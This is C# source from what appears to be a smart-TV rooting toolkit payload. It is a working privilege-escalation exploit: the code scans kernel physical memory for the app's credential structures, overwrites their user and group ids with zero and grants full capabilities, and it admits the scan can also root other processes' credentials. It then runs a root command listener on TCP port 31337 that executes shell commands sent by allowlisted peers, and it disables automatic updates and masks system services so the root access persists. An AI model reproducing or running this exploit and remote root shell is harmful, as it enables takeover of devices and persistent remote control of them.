    // writing a foreign pair blind.
    static bool SameCredPair(uint cred, uint real) { return cred != 0 && cred == real; }

    // Pointer-shape validation only: a real cred lives in the direct map, has a
    // small refcount and plausible ids.  Whether it is OURS is PatchCred's job
    // (uid == 5001); Python's _sane_cred is the same shape check.
    static bool SaneCred(uint phys)
    {
        if (phys < 0x20000000 || phys >= 0x60000000 || (phys & 3) != 0) return false;
        try
        {
            byte[] head = ReadPhys(phys, 36);
            if (U32(head, 0) > 0x10000) return false;          // cred->usage
            for (int o = 4; o < 36; o += 4)
                if (U32(head, o) > 0x1000000) return false;    // uid/gid..fsgid
            return U32(head, 4) < 0x100000;                    // uid
        }
        catch { return false; }
    }

    static bool PatchCred(uint cred)
    {
        if (cred >= 0xC0000000) cred = V2P(cred);
        // M4: only ever write a cred that is still OURS (uid 5001). A cred that
        // already reads 0 is rooted - either ours from an earlier pass, or (if a
        // bogus real_parent slipped through) init's. Writing it would touch a
        // foreign cred for nothing, so it counts as "already done".
        uint uid;
        try { uid = U32(ReadPhys(cred + 4, 4), 0); } catch { return false; }
        if (uid != 5001) return false;
        if (!SaneCred(cred)) return false;
        try
        {
            for (uint i = 0; i < 8; i++) Write32(cred + 4 + i * 4, 0);
            Write32(cred + 48, 0xFFFFFFFF); Write32(cred + 52, 0x3F);
            Write32(cred + 56, 0xFFFFFFFF); Write32(cred + 60, 0x3F);
            byte[] ids = ReadPhys(cred + 4, 32);
            for (int i = 0; i < 32; i++) if (ids[i] != 0) return false;
            // Drop the cached physmap pages so the next kernel access of this
            // PA is a miss.  Flush above writes the line back; without unmap,
            // attempt 3 of the 3.5 min boot saw uid=0 in our mapping while
            // getuid() stayed 5001.
            DropPages();
            return true;
        }
        catch { return false; }
    }

    // Content-scan fallback for the cold-boot attempt-1 state: our own task's
    // cred-pointer line can read stale (v27 cold boot: cred=00000000 for 20 s
    // while getuid() worked), but cred PAGES of non-hot processes read
    // coherently and the landmark child's cred is a fork COPY of ours from the
    // same cred_jar seconds earlier.  Scan outward from the child's cred page
    // (lower physical addresses first: ours was allocated before it and boot
    // slab growth carves pages roughly upward), patch every SANE uid-5001 cred
    // except the child's own, and stop the moment getuid() flips - the one that
    // roots us is ours.  Freed slab creds are excluded by SaneCred (the SLUB
    // freelist pointer overwrites cred->usage).  Bounded collateral: the scan
    // may root another uid-5001 app's cred before it reaches ours, so the
    // patch budget is PROCESS-WIDE (v30): it used to be per call, and the four
    // v29 rounds multiplied the documented "8" by up to four.  A slab cred
    // normally fits inside one page, so a page-local pattern find is correct
    // here; an offset-0 hit (the object starts in the previous page) is refused
    // rather than guessed at, without stopping the page.  The 0x60000000 stop
    // is an empirical v28-era success boundary, NOT the end of the direct map
    // (measured 2026-11-03: the linear map ends at phys 0x50400000, so
    // 0x60000000 is inside HighMem; 0x40000000-0x49C00000 is a no-map
    // carve-out - docs/OPEN-ISSUES.md item 2).  Keep the stop: AGENTS.md §9
    // forbids widening the sweep past proven RAM.  The video30 stub's
    // 0x46000000 hang line does NOT apply to video40 (the v28 probe read
    // phys 0x60000000 through the payload successfully).
    // Sim twin: cred_scan_near in tools/sim_rpc.py.
    static int _scanPatched = 0;   // process-wide collateral budget, reset per process
    static bool CredScanNear(uint childCred, out int patched)
    {
        patched = 0;
        const int MaxPatched = 8;   // v28 relaunch: 4 neighbours patched, ours
                                    // still stale.  v30: total per process.
        if (_scanPatched >= MaxPatched) return false;
        if (!Kptr(childCred)) return false;
        uint ccPhys = V2P(childCred);
        uint page0 = ccPhys & 0xFFFFF000;
        var pat = new byte[32];
        for (int i = 0; i < 4; i++)
        {
            BitConverter.GetBytes(5001u).CopyTo(pat, i * 8);
            BitConverter.GetBytes(100u).CopyTo(pat, i * 8 + 4);
        }
        const int MaxSteps = 256;   // +/- 1 MiB around the child's cred page
        for (int step = 0; step <= MaxSteps && getuid() != 0 && _scanPatched < MaxPatched; step++)
        {
            int[] dirs = step == 0 ? new[] { 0 } : new[] { -1, 1 };
            foreach (int dir in dirs)
            {
                uint page = page0 + (uint)(dir * step * 0x1000);
                if (page < 0x20000000 || page >= 0x60000000) continue;
                byte[] data;
                try { data = ReadPhys(page, 0x1000); } catch { continue; }
                int idx = IndexOf(data, pat);
                // v30: an ids pattern at offset 0-3 points at a cred object
                // that starts before this page, so this page-local read does
                // not contain its usage word - refuse that one hit, but keep
                // looking on this page.  The old `while (idx >= 4)` stopped
                // the whole page at the first such hit.
                while (idx >= 0)
                {
                    if (idx >= 4)
                    {
                        uint credPhys = page + (uint)idx - 4;
                        if (credPhys != ccPhys && PatchCred(credPhys))
                        {
                            patched++;
                            _scanPatched++;
                            if (getuid() == 0) return true;
                            if (_scanPatched >= MaxPatched) return false;
                        }
                    }
                    idx = IndexOf(data, pat, idx + 1);
                }
            }
        }
        return false;
    }

    // ---- v38.1: high-allocation probe (read-only diagnostic) -------------------
    // Why a parent/cred at/above 0xE0000000 never reads coherently has exactly
    // two candidate causes (cache visibility is closed: v28 measured uid ==
    // plain garbage through two VA geometries):
    //   (a) wrong translation - a high VA is not a linear-map address, so
    //       `va - 0xA0000000` reads the wrong frame (junk = other RAM,
    //       0xFF = unbacked).  MEASURED 2026-11-03: the linear map ends at
    //       VA 0xF0400000 (zoneinfo), and the failing "high" band sits at
    //       its START - phys 0x40000000-0x49C00000 is a 156 MiB no-map
    //       carve-out (DT reserved@0-4) no slab object ever allocates in;
    //       see the Kptr comment above and docs/OPEN-ISSUES.md item 2;
    //   (b) video40 returns wrong bytes even for the frame it is pointed at.
    // This probe is the measurement that tells them apart.  READS ONLY: no
    // Write32, no PatchCred.  It runs once, in the fast-mode gate branch right
    // before the existing fast-exit, under a 2.5 s stopwatch so the attempt-1
    // exit stays fast.  The gate, Kptr and every timing are untouched (trap 16).
    //
    // v38.1 (code review): tasks are NOT page-aligned (0xe2df7300 sits at page
    // offset 0x300), so the first cut that probed page+0x400/page+0x3F8 could
    // never hit a real task and would always have reported "miss".  The probe
    // now works on task ADDRESSES:
    //   linear      - CommAt(parent) reads our per-run tag at the translated
    //                 parent address itself: the read path got the right frame
    //                 and still returned junk cred words;
    //   elsewhere   - sweep proven RAM (0x20000000..0x40000000, the band
    //                 LocateInit/CredScanNear/the tail walks already cover) for
    //                 the per-run tag at ANY offset (slab objects are not
    //                 page-aligned), verify the NUL follow-byte one past the tag
    //                 (hit+len, across the page edge), take the task as
    //                 hit-0x400, and accept it only when its children list
    //                 (task+0x2F8, next OR prev) contains &child->sibling =
    //                 child+0x300 - fork() links the sibling member, not tasks
    //                 (0x23C), and the pontusml DWARF confirms
    //                 children=0x2F8/sibling=0x300 beside the
    //                 TV-measured 0x2F0/0x2F4/0x3F8/0x400.  at= is the TASK
    //                 address; cuid=5001 there would make a locate-and-patch
    //                 read path possible without touching the gate;
    //   cred-elsewhere - parent low, cred high: locate the ids pattern (every
    //                 hit per page; an offset-0..3 hit is skipped, not
    //                 page-closing, as in CredScanNear) and turn the physical
    //                 cred into a VA before CredUid.
    // The translated page (0x40000000..0x5FFFFFFF) is only ever POINT-read -
    // the access class the direct-probe phead=/pplain= lines have used since
    // v28.  Full-page reads are slower than the first cut's 16-byte probe, so
    // the 2.5 s budget may stop the sweep inside the +/-16 MiB requested range;
    // cov= is the range ACTUALLY read and a miss is inconclusive, not evidence
    // of absence.
    // Twin: high_alloc_probe in tools/sim_rpc.py.

    static void HighAllocProbe(uint child, uint parent, uint cred)
    {
        const int BudgetMs = 2500;     // attempt 1 must still exit fast
        const int SpanPages = 4096;    // +/- 16 MiB requested around the anchor page
        var sw = System.Diagnostics.Stopwatch.StartNew();
        byte[] selfTag = _selfTagBytes;    // Main()'s per-run PR_SET_NAME
        // Search the per-run tag ("PHYSRPT"+hex(pid), 8..15 bytes) per page and
        // verify the NUL follow-byte ONE PAST THE TAG, at hit+commPat.Length
        // (one cross-page byte read, only on candidate hits).  v44: the v38.1
        // check was hardcoded to hit+8, correct only for the old constant
        // "PHYSRPT1"; every real tag (pid >= 16 -> 2+ hex digits) has a hex digit
        // at byte 8, so `hits` stayed 0 and the sweep could only ever say miss.
        // A carry across pages would be order-dependent: the outward +/-step
        // walk does NOT visit physically adjacent pages consecutively.
        var commPat = selfTag;
        bool parentHigh = Kptr(parent) && parent >= 0xE0000000;

        // 1. the translated parent address, point-read: is the parent task there?
        bool pComm = false;
        uint pPage = 0, pCred = 0;
        uint pUid = 0xFFFFFFFF;
        if (parentHigh && V2P(parent) >= 0x20000000 && V2P(parent) < 0x60000000)
        {
            pPage = V2P(parent) & 0xFFFFF000;
            pComm = CommAt(parent, selfTag);
            try { pCred = U32(ReadPhys(V2P(parent) + O_CRED, 4), 0); } catch { }
            if (Kptr(pCred)) pUid = CredUid(pCred);
        }

        string verdict;
        uint atPage = 0, atCred = 0, uid = 0xFFFFFFFF;
        int hits = 0;
        uint covLo = 0, covHi = 0;
        bool found = pComm;
        if (found)
        {
            verdict = "linear";
            atPage = V2P(parent);   // the TASK address, not the page base
            atCred = pCred;
            uid = pUid;
        }
        else if (parentHigh)
        {
            // 2. walk outward from the child's page; find the per-run tag at any
            // offset (tasks are slab objects, not page-aligned; the NUL
            // follow-byte one past the tag is verified across the page edge),
            // take the task as hit-0x400, and require the children list to link
            // the child's sibling member - a freed or unrelated look-alike fails
            // this check.
            uint cPage = V2P(child) & 0xFFFFF000;
            uint want = child + O_SIBLING;
            for (int step = 0; step <= SpanPages && !found && sw.ElapsedMilliseconds < BudgetMs; step++)
            {
                int[] dirs = step == 0 ? new[] { 0 } : new[] { -1, 1 };
                foreach (int dir in dirs)
                {
                    long p = (long)cPage + (long)dir * step * 0x1000;
                    if (p < 0x20000000 || p >= 0x40000000) continue;
                    uint page = (uint)p;
                    if (covLo == 0 || page < covLo) covLo = page;
                    if (page > covHi) covHi = page;
                    byte[] data;
                    try { data = ReadPhys(page, 0x1000); } catch { continue; }
                    int idx = IndexOf(data, commPat);
                    while (idx >= 0 && !found)
                    {
                        long hitPa = (long)page + idx;
                        long taskPa = hitPa - O_COMM;
                        if (taskPa >= 0x20000000)
                        {
                            try
                            {
                                // comm is NUL-terminated one past the per-run
                                // tag, which can live in the next page; ReadPhys
                                // reaches it (v44: was a hardcoded +8)
                                if (ReadPhys((uint)hitPa + (uint)commPat.Length, 1)[0] == 0)
                                {
                                    hits++;
                                    byte[] nb = ReadPhys((uint)taskPa + O_CHILDREN, 8);
                                    if (U32(nb, 0) == want || U32(nb, 4) == want)
                                    {
                                        found = true;
                                        atPage = (uint)taskPa;
                                        try { atCred = U32(ReadPhys((uint)taskPa + O_CRED, 4), 0); } catch { }
                                        if (Kptr(atCred)) uid = CredUid(atCred);
                                    }
                                }
                            }
                            catch { }
                        }
                        idx = IndexOf(data, commPat, idx + 1);
                    }
                }
            }
            verdict = found ? "elsewhere" : (hits > 0 ? "comm-only" : "miss");
        }
        else
        {
            // Parent low but its cred pointer is the high object: locate cred
            // CONTENT (the ids pattern, as CredScanNear sees it) and compare
            // the frame.  Locate only - never patched.
            verdict = "cred-miss";
            uint anchor = V2P(child) & 0xFFFFF000;
            uint childCredPhys = 0;
            try
            {
                uint cc = U32(ReadPhys(V2P(child) + O_CRED, 4), 0);
                if (Kptr(cc)) childCredPhys = V2P(cc);
                // the child's cred can itself be the high object (v30/v31 boots:
                // ccred=e2c35300) - its translated page is then outside the
                // sweep and the child's TASK page (low, the walk read its comm)
                // is the anchor
                if (childCredPhys >= 0x20000000 && childCredPhys < 0x40000000)
                    anchor = childCredPhys & 0xFFFFF000;
            }
            catch { }
            var pat16 = new byte[16];
            for (int i = 0; i < 2; i++)
            {
                BitConverter.GetBytes(5001u).CopyTo(pat16, i * 8);
                BitConverter.GetBytes(100u).CopyTo(pat16, i * 8 + 4);
            }
            for (int step = 0; step <= SpanPages && !found && sw.ElapsedMilliseconds < BudgetMs; step++)
            {
                int[] dirs = step == 0 ? new[] { 0 } : new[] { -1, 1 };
                foreach (int dir in dirs)
                {
                    long p = (long)anchor + (long)dir * step * 0x1000;
                    if (p < 0x20000000 || p >= 0x40000000) continue;
                    uint page = (uint)p;
                    if (covLo == 0 || page < covLo) covLo = page;
                    if (page > covHi) covHi = page;
                    byte[] data;
                    try { data = ReadPhys(page, 0x1000); } catch { continue; }
                    int idx = IndexOf(data, pat16);
                    while (idx >= 0 && !found)
                    {
                        if (idx >= 4)
                        {
                            uint hitCred = page + (uint)idx - 4;
                            // The ids pattern repeats every 8 bytes inside one
                            // cred, so skip the whole object, not just its
                            // start: the child's cred is a fork COPY that always
                            // holds OUR ids (review 2026-10-26).
                            if (childCredPhys != 0 && hitCred >= childCredPhys &&
                                hitCred < childCredPhys + 0x40)
                            {
                                idx = IndexOf(data, pat16, idx + 1);
                                continue;
                            }
                            found = true;
                            atPage = page;
                            atCred = hitCred;
                            // CredUid wants a kernel VA; atCred is physical
                            uid = CredUid((atCred + PHYS_OFF) & 0xFFFFFFFF);
                            verdict = "cred-elsewhere";   // the translated frame (>= 0x40000000) can never equal this
                        }
                        idx = IndexOf(data, pat16, idx + 1);
                    }
                }
            }
        }
        DropPages();
        Beacon("high-scan C=" + child.ToString("x8") +
               " P=" + parent.ToString("x8") +
               " pp=" + (parentHigh ? pPage.ToString("x8") : "-") +
               " cp=" + (Kptr(cred) ? (V2P(cred) & 0xFFFFF000).ToString("x8") : "-") +
               " pc=" + (pComm ? 1 : 0) +
               " hits=" + hits +
               " at=" + (found ? atPage.ToString("x8") : "-") +
               " cred=" + (found ? atCred.ToString("x8") : "-") +
               " cuid=" + UidWord(uid) +
               " cov=" + (covLo != 0 ? covLo.ToString("x8") + "-" + covHi.ToString("x8") : "-") +
               " ms=" + sw.ElapsedMilliseconds +
               " verdict=" + verdict);
    }

    // Parent-cred uid of a PHYRFORK, for the hunt latch.
    // 5001 = ours.  Anything else used to be skip-orphan. v22 still dropped
    // attempt 1 when the stale parent cred read as some uid other than 0 /
    // 0xFFFFFFFF (cold boot 2026-10-25: seen=1 skip-orphan=1, child=0).
    // v23 latches every new PHYRFORK not in `pre`; PatchCred still writes
    // uid 5001 only. Twin: tools/sim_rpc.py hunt_new_phyrfork.
    static uint ChildParentUid(uint child)
    {
        uint saw = 0xFFFFFFFF;
        foreach (uint po in new uint[] { 0x2F0, 0x2F4 })
        {
            uint parent = 0;
            try { parent = U32(ReadPhys(V2P(child) + po, 4), 0); } catch { continue; }
            if (!Kptr(parent) || parent == child) continue;
            uint cred = 0, real = 0;
            try { cred = U32(ReadPhys(V2P(parent) + O_CRED, 4), 0); } catch { }
            uint u = CredUid(cred);
            if (u == 5001) return 5001;
            if (u != 0xFFFFFFFF) saw = u;
            try { real = U32(ReadPhys(V2P(parent) + O_REAL, 4), 0); } catch { }
            if (Kptr(real))
            {
                uint ru = CredUid(real);
                if (ru == 5001) return 5001;
                if (ru != 0xFFFFFFFF) saw = ru;
            }
        }
        return saw;
    }

    static void KillChildren()
    {
        foreach (int pid in ChildPids)
        {
            try { if (pid > 0) kill(pid, SIGKILL); } catch { }
        }
        ReapChildren();
    }

    static bool PeerAllowed(string ip)
    {
        // Fail CLOSED.  deploy.sh writes rootchan.allow BEFORE the DLL, so a
        // missing/unreadable file means "not installed by the toolkit", not
        // "let the whole LAN in".  A hand-copied payload needs the file too
        // (see AGENTS.md).
        try
        {
            if (!File.Exists(AllowFile)) return false;
            foreach (string line in File.ReadAllLines(AllowFile))
            {
                string s = line.Trim();
                if (s.Length == 0 || s.StartsWith("#")) continue;
                if (s == ip) return true;
            }
            return false;
        }
        catch { return false; }
    }

    // Reap landmark children that have already exited.  waitpid is called for an
    // exact pid with WNOHANG - never -1 - so a child started by .NET's own
    // Process.Start (Run/AutoUpdateOff) is never stolen from the runtime.
    static void ReapChildren()
    {
        for (int i = ChildPids.Count - 1; i >= 0; i--)
        {
            try
            {
                int status;
                int r = waitpid(ChildPids[i], out status, WNOHANG);
                if (r == ChildPids[i] || r < 0) ChildPids.RemoveAt(i);
            }
            catch { ChildPids.RemoveAt(i); }
        }
    }

    // Bind the address the TV would use to REACH the recorded PC, not 0.0.0.0.
    // A wildcard listener is reachable from every interface the set brings up
    // (Wi-Fi Direct, tethering, ...) even though PeerAllowed still filters the
    // peer.  Deriving the address from the route to the PC picks the right
    // interface by construction and needs no knowledge of the laptop's IP - the
    // deploy that records rootchan.host is what makes it automatic.
    // No route yet (TV offline at payload start) -> ANY, and say so: a working
    // channel is better than a closed port on a set that may come up later.
    static IPAddress BindAddress()
    {
        try
        {
            IPAddress pc;
            if (!IPAddress.TryParse(HostAddr(), out pc)) return IPAddress.Any;
            using (var probe = new Socket(AddressFamily.InterNetwork,
                                          SocketType.Dgram, ProtocolType.Udp))
            {
                probe.Connect(new IPEndPoint(pc, 9));      // route lookup only
                var local = probe.LocalEndPoint as IPEndPoint;
                if (local != null && !local.Address.Equals(IPAddress.Any))
                    return local.Address;
            }
        }
        catch { }
        return IPAddress.Any;
    }

    static TcpListener ListenOn(IPAddress want, out IPAddress bound)
    {
        try
        {
            var l = new TcpListener(want, 31337);
            l.Start();
            bound = want;
            return l;
        }
        catch (Exception e)
        {
            Beacon("chan bind " + want + " failed (" + e.Message + "), using any");
            var l = new TcpListener(IPAddress.Any, 31337);
            l.Start();
            bound = IPAddress.Any;
            return l;
        }
    }

    static void RootChannel()
    {
        // A failed bind used to end RootChannel and throw away a successful root
        // (the process then exited as a fast attempt).  Keep trying instead: the
        // port can be in TIME_WAIT or the address may come up seconds later.
        while (true)
        {
            TcpListener l = null;
            try
            {
                IPAddress bound;
                l = ListenOn(BindAddress(), out bound);
                Beacon("ROOTCHAN 31337 uid=" + getuid() + " bind=" + bound);
                // The TV's address can move (DHCP, Wi-Fi reconnect).  A fixed bind
                // would then be a dead port until the app restarted, so re-derive
                // it every 30 s and listen again when it changes.  Pending()
                // polling (not a blocking accept) is what makes that possible.
                DateTime nextCheck = DateTime.UtcNow.AddSeconds(30);
                while (true)
                {
                    if (DateTime.UtcNow >= nextCheck)
                    {
                        nextCheck = DateTime.UtcNow.AddSeconds(30);
                        IPAddress now = BindAddress();
                        if (!now.Equals(bound))
                        {
                            try { l.Stop(); } catch { }
                            l = ListenOn(now, out bound);
                            Beacon("chan rebind " + bound);
                        }
                    }
                    if (!l.Pending())
                    {
                        Thread.Sleep(250);
                        continue;
                    }
                    using (var c = l.AcceptTcpClient())
                    {
                        string ip = "";
                        try { ip = ((IPEndPoint)c.Client.RemoteEndPoint).Address.ToString(); } catch { }
                        if (!PeerAllowed(ip))
                        {
                            Beacon("chan deny " + ip);
                            c.Close();
                            continue;
                        }
                        try { Serve(c); } catch (Exception e) { Beacon("chan " + e.Message); }
                    }
                }
            }
            catch (Exception e)
            {
                // The listener that just threw may still hold 31337 in the
                // socket table; without Stop() the next bind can fail until the
                // socket is collected.
                try { if (l != null) l.Stop(); } catch { }
                Beacon("chan fail " + e.Message + " (retrying in 5s)");
                Thread.Sleep(5000);
            }
        }
    }

    const int MaxCmd = 4096;          // one command line over 31337
    const int MaxPending = 8192;      // bytes accepted without a newline

    static bool Send(NetworkStream s, string text)
    {
        try
        {
            byte[] b = Encoding.UTF8.GetBytes(text);
            s.Write(b, 0, b.Length);
            s.Flush();
            return true;
        }
        catch { return false; }
    }

    static void Serve(TcpClient c)
    {
        var s = c.GetStream();
        // RootChannel serves one client at a time, so a silent or half-open
        // connection used to own the channel forever (the same class of wedge as
        // the v12 pipe bug, one layer up).  Bound every blocking call.
        s.ReadTimeout = 30000;
        s.WriteTimeout = 30000;
        var buf = new byte[8192];
        var sb = new StringBuilder();
        while (true)
        {
            int n;
            try { n = s.Read(buf, 0, buf.Length); }
            catch (Exception) { return; }      // timeout/reset: drop this client
            if (n <= 0) return;
            sb.Append(Encoding.UTF8.GetString(buf, 0, n));
            string all = sb.ToString();
            int nl;
            while ((nl = all.IndexOf('\n')) >= 0)
            {
                string cmd = all.Substring(0, nl).Trim();
                all = all.Substring(nl + 1);
                if (cmd.Length == 0) continue;
                if (cmd == "exit") return;
                if (cmd.Length > MaxCmd)
                {
                    Send(s, "ERR command too long (" + cmd.Length + " > " + MaxCmd + ")\n__END__\n");
                    return;
                }
                Send(s, Run(cmd) + "\n__END__\n");
            }
            if (all.Length > MaxPending)
            {
                Send(s, "ERR no newline within " + MaxPending + " bytes\n__END__\n");
                return;
            }
            sb.Clear();
            sb.Append(all);
        }
    }

    const int RunTimeoutMs = 120000;      // one command line; deploy/uninstall fit
    const int RunOutputMax = 1024 * 1024; // never slurp a tmpfs-filling command
    static int _runSeq = 0;

    static string Run(string cmd)
    {
        string outf = null;
        try
        {
            // Unique per call: AutoUpdateOff runs on a background thread while a
            // channel command can be executing, and the old fixed
            // /tmp/.dsh_cmd.out had both writing the same file.
            int n = System.Threading.Interlocked.Increment(ref _runSeq);
            string baseName = "/tmp/.dsh_cmd." + Environment.ProcessId + "." + n;
            outf = baseName + ".out";
            // Redirect INSIDE the shell, not through a pipe: a pipe is closed
            // only when every descendant closes it, and ReadToEnd() then blocks
            // forever if one outlives the timeout (a single `grep -r /opt` wedged
            // the channel until the TV was power-cycled).  The command is passed
            // as an ARGUMENT ($2), never spliced into the -c string, so `}`, `;`
            // or quotes in it cannot break the wrapper.
            // `ulimit -f 2048` caps the redirect file at ~1-2 MiB (512/1024-byte
            // blocks depending on the shell): the 1 MiB read cap below bounded
            // only what WE read, while /tmp is tmpfs, so `yes` could fill RAM
            // until the 120 s kill (review P2, 2026-10-26).
            var psi = new System.Diagnostics.ProcessStartInfo("/bin/sh");
            psi.ArgumentList.Add("-c");
            psi.ArgumentList.Add("exec > \"$1\" 2>&1; ulimit -f 2048 2>/dev/null; exec /bin/sh -c \"$2\"");
            psi.ArgumentList.Add("_");       // $0
            psi.ArgumentList.Add(outf);      // $1
            psi.ArgumentList.Add(cmd);       // $2
            psi.UseShellExecute = false;
            using (var p = System.Diagnostics.Process.Start(psi))
            {
                if (p == null) return "ERR spawn";
                bool exited = p.WaitForExit(RunTimeoutMs);
                if (!exited)
                {
                    try { p.Kill(true); } catch { }   // whole process tree
                    Thread.Sleep(250);
                }
                string outp = ReadCapped(outf);
                if (!exited)
                    outp = (outp + "\n[timeout: killed after " +
                            (RunTimeoutMs / 1000) + "s]").Trim();
                return outp.TrimEnd();
            }
        }
        catch (Exception ex) { return "ERR " + ex.GetType().Name + ": " + ex.Message; }
        finally { try { if (outf != null) File.Delete(outf); } catch { } }
    }

    static string ReadCapped(string path)
    {
        try
        {
            using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read,
                                           FileShare.ReadWrite))
            {
                long len = fs.Length;
                int take = (int)Math.Min(len, RunOutputMax);
                var buf = new byte[take];
                int off = 0;
                while (off < take)
                {
                    int r = fs.Read(buf, off, take - off);
                    if (r <= 0) break;
                    off += r;
                }
                string s = Encoding.UTF8.GetString(buf, 0, off);
                if (len > RunOutputMax)
                    s += "\n[output truncated at " + RunOutputMax + " bytes of " +
                         len + "]";
                return s;
            }
        }
        catch { return ""; }
    }

    // The TV will happily replace the app we live in, which would undo the root, so
    // re-assert the menu setting at every boot. This is the same key the UI writes
    // (found in SWUAutoUpgrade's string table), and 0 means "off".
    static void AutoUpdateOff()
    {
        const string k = "db/menu/support/softwareupdate/autoupdate";
        try
        {
            Run("buxton2ctl set-int32 system " + k + " 0");
            Run("buxton2ctl set-int32 user " + k + " 0");
            Beacon("autoupdate " + Run("buxton2ctl get system " + k));
        }
        catch (Exception e) { Beacon("autoupdate fail " + e.Message); }
    }

    // v42: durable service suppression.  The debloat tooling masks units by
    // symlinking /dev/null into /run/systemd/system, but /run is tmpfs, so the
    // masks die at reboot.  Re-apply them here, on a background thread, with the
    // same sequence the manual tool uses (see debloat/models/qnx1d/
    // v42-design-brief.md): masks -> ONE daemon-reload -> stop -> kill
    // stragglers -> picture guard + persistent loop -> restart-loop check.
    //
    // Policy lives in ROOT-OWNED files on /opt, never in share/: that tree is
    // writable by the browser app (uid 5001) and this step executes what it
    // reads.  A missing list = skip (deleting the file is the documented
    // revert to stock).
    const string MaskList = "/opt/usr/data/debloat-masks.txt";
    const string KillList = "/opt/usr/data/debloat-kill.txt";
    // v49: the app half of the debloat.  A vendor package update (the preload
    // updater, observed 2026-11-12) rewrites package_app_info.app_disable back
    // to false and removes the canalysis/pisa sentinels, so re-assert both at
    // boot.  Gated by an ARMED marker: apply.sh creates it, restore.sh removes
    // it, so a TV that never ran the debloat apply is never touched.
    const string AppList = "/opt/usr/data/debloat-apps.txt";
    const string SentinelList = "/opt/usr/data/debloat-sentinels.txt";
    const string EnforceFile = "/opt/usr/data/debloat-enforce";
    const string PkgDb = "/opt/dbspace/.pkgmgr_parser.db";
    const string SentinelDir = "/opt/usr/share/systemd/system";
    const string MaskRunDir = "/run/systemd/system";
    // v50: dbus1-generator emits one .busname unit per D-Bus activation file.
    // If the generated unit keeps the name registered while its service is
    // masked, kdbus holds a caller's message for the whole method timeout
    // instead of returning "no owner" (the 2026-12-20 soundbar volume stall:
    // hdmicec -> org.tizen.tv.logger -> data-service.service).  Stop those
    // activation units too so callers fail immediately.
    const string GeneratorLateDir = "/run/systemd/generator.late";
    // /run is deliberately not searched for existence: our own mask lives there.
    static readonly string[] UnitDirs = {
        "/etc/systemd/system", "/usr/lib/systemd/system",
        "/lib/systemd/system", "/prd/usr/lib/systemd/system" };

    // A policy line becomes part of a shell command, so only bare names pass.
    static bool BareName(string s)
    {
        if (s.Length == 0 || s.Length > 128) return false;
        foreach (char c in s)
            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '@' || c == '.' || c == '_' || c == '-'))
                return false;
        return true;
    }

    // null = file missing/unreadable (policy step skipped, fail-open)
    static string[] ReadPolicy(string path)
    {
        try
        {
            if (!File.Exists(path)) return null;
            var lines = File.ReadAllLines(path);
            var kept = new List<string>();
            foreach (string raw in lines)
            {
                string s = raw.Trim();
                if (s.Length == 0 || s[0] == '#') continue;
                if (!BareName(s)) continue;    // never execute junk from a file
                kept.Add(s);
            }
            return kept.ToArray();
        }
        catch { return null; }
    }

    static bool ExistsAt(string p)
    {
        try { return File.Exists(p) || Directory.Exists(p); } catch { return false; }
    }

    static bool UnitExists(string unit)
    {
        foreach (string d in UnitDirs)
            if (ExistsAt(d + "/" + unit)) return true;
        return false;
    }

    // Run() returns the command's output but not its status; make the status
    // explicit so a failure is never mistaken for silence.
    static bool RunOk(string cmd)
    {
        return Run(cmd + " && echo __OK || echo __FAIL").Contains("__OK");
    }

    // Return the generated busname units whose Service= is one of the masked
    // units.  Only generator.late is searched: the vendor's hand-written
    // *.busname units (SWU/firmware) return an error promptly and are not the
    // kdbus activation path that hangs.  readOk=false is reported, never
    // treated as "nothing to do".
    static List<string> GeneratedBusNamesFor(HashSet<string> services, out bool readOk)
    {
        var found = new List<string>();
        readOk = true;
        try
        {
            if (!Directory.Exists(GeneratorLateDir)) return found;
            foreach (string path in Directory.GetFiles(GeneratorLateDir, "*.busname"))
            {
                try
                {
                    string service = null;
                    foreach (string raw in File.ReadAllLines(path))
                    {
                        string line = raw.Trim();
                        if (line.StartsWith("Service=", StringComparison.Ordinal))
                        {
                            service = line.Substring("Service=".Length).Trim();
                            break;
                        }
                    }
                    if (service != null && services.Contains(service))
                        found.Add(Path.GetFileName(path));
                }
                catch { readOk = false; }
            }
        }
        catch { readOk = false; }
        return found;
    }

    static int ActiveUnitCount(string names, string output)
    {
        int left = 0, seen = 0;
        foreach (string raw in output.Split('\n'))
        {
            string state = raw.Trim();
            if (state.Length == 0) continue;
            seen++;
            if (state == "active" || state == "activating" || state == "reloading" ||
                state == "deactivating") left++;
        }
        // is-active prints one line per unit.  An unreadable/short answer must
        // not look like success.
        int expected = 0;
        foreach (char c in names) if (c == ' ') expected++;
        expected++;
        if (seen < expected) return -1;
        return left;
    }

    static void MaskServices()
    {
        if (getuid() != 0) { Beacon("masks skip uid=" + getuid()); return; }
        var units = ReadPolicy(MaskList);
        if (units == null || units.Length == 0)
        {
            Beacon("masks skip (no " + MaskList + ")");
            return;
        }
        Beacon("masks begin n=" + units.Length);

        int masks = 0, stopped = 0, killed = 0, fail = 0, missing = 0;
        var live = new List<string>();
        foreach (string u in units)
        {
            // The payload SKIPS a name with no unit file and keeps going: this
            // runs unattended at boot, and a vendor rename in an OTA must not
            // fail the whole step every time (mask.sh, which has a human at the
            // keyboard, aborts instead - the difference is deliberate).
            if (!UnitExists(u)) { missing++; continue; }
            live.Add(u);
            if (ExistsAt(MaskRunDir + "/" + u)) { masks++; continue; }   // idempotent
            if (RunOk("ln -sf /dev/null " + MaskRunDir + "/" + u)) masks++;
            else fail++;
        }
        // ONE reload before any stop: the masks are inert until this runs.
        if (!RunOk("systemctl daemon-reload")) fail++;

        // ONE batched, NON-BLOCKING stop.  A per-unit blocking loop is wrong
        // here: systemd serialises the calls, and one service with a slow
        // ExecStop (measured ~11 s, several of them on this set) burns the
        // whole budget - the first v42 run stopped 2 of 24 and still hit a
        // 45 s deadline while 16 binaries were alive.  --no-block queues every
        // job at once, so they stop in parallel, and the confirmation comes
        // from the list-units dump below (not from systemctl's exit code).
        if (live.Count > 0)
        {
            string batch = "systemctl --no-block stop";
            foreach (string u in live) batch += " " + u;
            Run(batch);
        }

        // Kill stragglers: processes whose /proc/<pid>/exe is a listed binary
        // (launchpad copies ignore systemctl stop, and a kill also lets a slow
        // stop job finish).  Optional file: without it the pass is skipped.
        var bins = ReadPolicy(KillList);
        if (bins != null && bins.Length > 0)
        {
            var want = new HashSet<string>();
            foreach (string b in bins) { want.Add("/usr/bin/" + b); want.Add("/prd/usr/bin/" + b); }
            try
            {
                foreach (string dir in Directory.GetDirectories("/proc"))
                {
                    string pid = Path.GetFileName(dir);
